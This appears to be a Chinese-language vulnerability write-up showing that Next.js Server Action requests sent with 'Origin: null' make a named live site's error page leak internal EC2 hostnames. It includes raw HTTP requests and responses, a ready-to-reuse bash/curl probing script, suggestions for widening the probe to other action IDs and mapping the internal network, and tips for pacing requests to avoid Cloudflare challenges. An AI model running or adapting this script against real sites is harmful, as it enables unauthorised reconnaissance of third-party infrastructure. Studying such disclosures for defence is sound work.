# Next.js Server Action + Origin: null → 500 错误页匿名泄露后端 EC2 主机名

## 1. 现象（原始请求/响应）

请求：

```http
POST /ingresar HTTP/2
Host: afi.invertironline.com
Accept: text/x-component
Next-Action: 6068f1f9cb08e65976d2795c8c134fe5e2c016eb48
Origin: null
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="0"

["$undefined","$K1"]
------X
Content-Disposition: form-data; name="1_username"

a@b.c
------X
Content-Disposition: form-data; name="1_password"

x
------X
Content-Disposition: form-data; name="1_rememberUser"

false
------X--
```

响应（关键片段）：

```http
HTTP/2 500
content-type: text/html; charset=utf-8
vary: rsc, next-router-state-tree, next-router-prefetch, next-router-segment-prefetch, Accept-Encoding
cache-control: private, no-cache, no-store, max-age=0, must-revalidate
x-powered-by: Next.js
cf-cache-status: DYNAMIC
server: cloudflare
```

```html
<title>500: Internal Server Error</title>
...
<script id="__NEXT_DATA__" type="application/json">
{"props":{"pageProps":{"statusCode":500,"hostname":"ip-10-158-20-44.ec2.internal"}},...}
</script>
```

同一请求间隔 ≥3s 重放三次，命中的 hostname 分别为：

```
ip-10-158-24-105.ec2.internal
ip-10-158-20-44.ec2.internal
ip-10-158-24-79.ec2.internal
```

⇒ 后端至少 3 台 EC2 实例，10.158.x 内网。

## 2. 对照实验（证明是 Origin: null 特例，不是缓存/巧合）

Origin 换成 `https://evil.example` / `http://localhost` / `https://www.invertironline.com`：

```http
HTTP/2 500
content-type: text/x-component
```

```
0:{"a":"$@1","f":"","b":"efa389a8ff043e7f911d5f9ae319361c36e0c0e0"}
1:E{"digest":"220081126@E80"}
```

98 字节，无 HTML 片段、无 hostname。三条对照全部一致。

## 3. 原理

- Next.js Server Action 请求走 RSC 协议（`Accept: text/x-component`，`Next-Action: <actionId>`）。
- 取值为字面量 `null` 的 `Origin` 会被框架判定为不安全/异常调用来源，走的是「非 RSC 上下文」的错误处理分支，最终渲染 pages-router 的 `pages/_error`（HTML，`text/html`）。
- 该站点自定义的 `_error` 页把 `os.hostname()` 一类值塞进了 `pageProps`，SSR 时内联进 `__NEXT_DATA__`，于是未认证者读到 EC2 内部主机名。

## 4. 可复用脚本

```bash
#!/usr/bin/env bash
# usage: ./nextjs_origin_null_hostname.sh https://afi.invertironline.com /ingresar <NEXT_ACTION_ID>
set -u
HOST="$1"; PATHX="$2"; ID="$3"

post() { # $1 = Origin 值
  curl -sk --noproxy '*' -D - -o /tmp/nx.body -X POST "${HOST}${PATHX}" \
    -H 'Accept: text/x-component' \
    -H "Next-Action: ${ID}" \
    -H "Origin: $1" \
    -F '0=["$undefined","$K1"]' \
    -F '1_username=a@b.c' \
    -F '1_password=x' \
    -F '1_rememberUser=false'
  echo "[origin=$1] size=$(wc -c </tmp/nx.body)"
  grep -o '"hostname":"[^"]*"' /tmp/nx.body || echo "  (no hostname)"
}

post 'null'                     # 期望 text/html + hostname
sleep 3
post 'null'                     # 期望换一台实例的 hostname
sleep 3
post 'https://evil.example'     # 期望 text/x-component + 98B + 无 hostname（对照）
```

## 5. 判据总结

| 条件 | 结果 |
|---|---|
| `Origin: null` + 合法 Next-Action | 500 / text/html / 含 `"hostname":"ip-10-…ec2.internal"` |
| 任意其它 Origin | 500 / text/x-component / ~98B / 仅 digest |
| 间隔重放 | hostname 在不同 ip-10-x 间跳变 → 多实例 |

成立条件 = 「Origin: null 返回 HTML 错误页且含 hostname」且「换 Origin 即失去 hostname」。

## 6. 后续可做

- 收集页面/JS 中其它 Server Action id，逐个用同样手法打（`Origin: null` 触发错误页），看是否还有别的 pageProps 字段被回显（env、版本、内部 URL）。
- 内网主机名 → 结合 DNS/证书透明日志反查同网段资产；10.158.0.0/16 属私有段，仅作为拓扑情报。

## 7. 注意

- 只读探测，不发真实凭据；本例 username/password 用占位值即可触发错误路径。
- Cloudflare 前置时保持 ≥3s 间隔，避免触发质询；`--noproxy '*'` 必须加。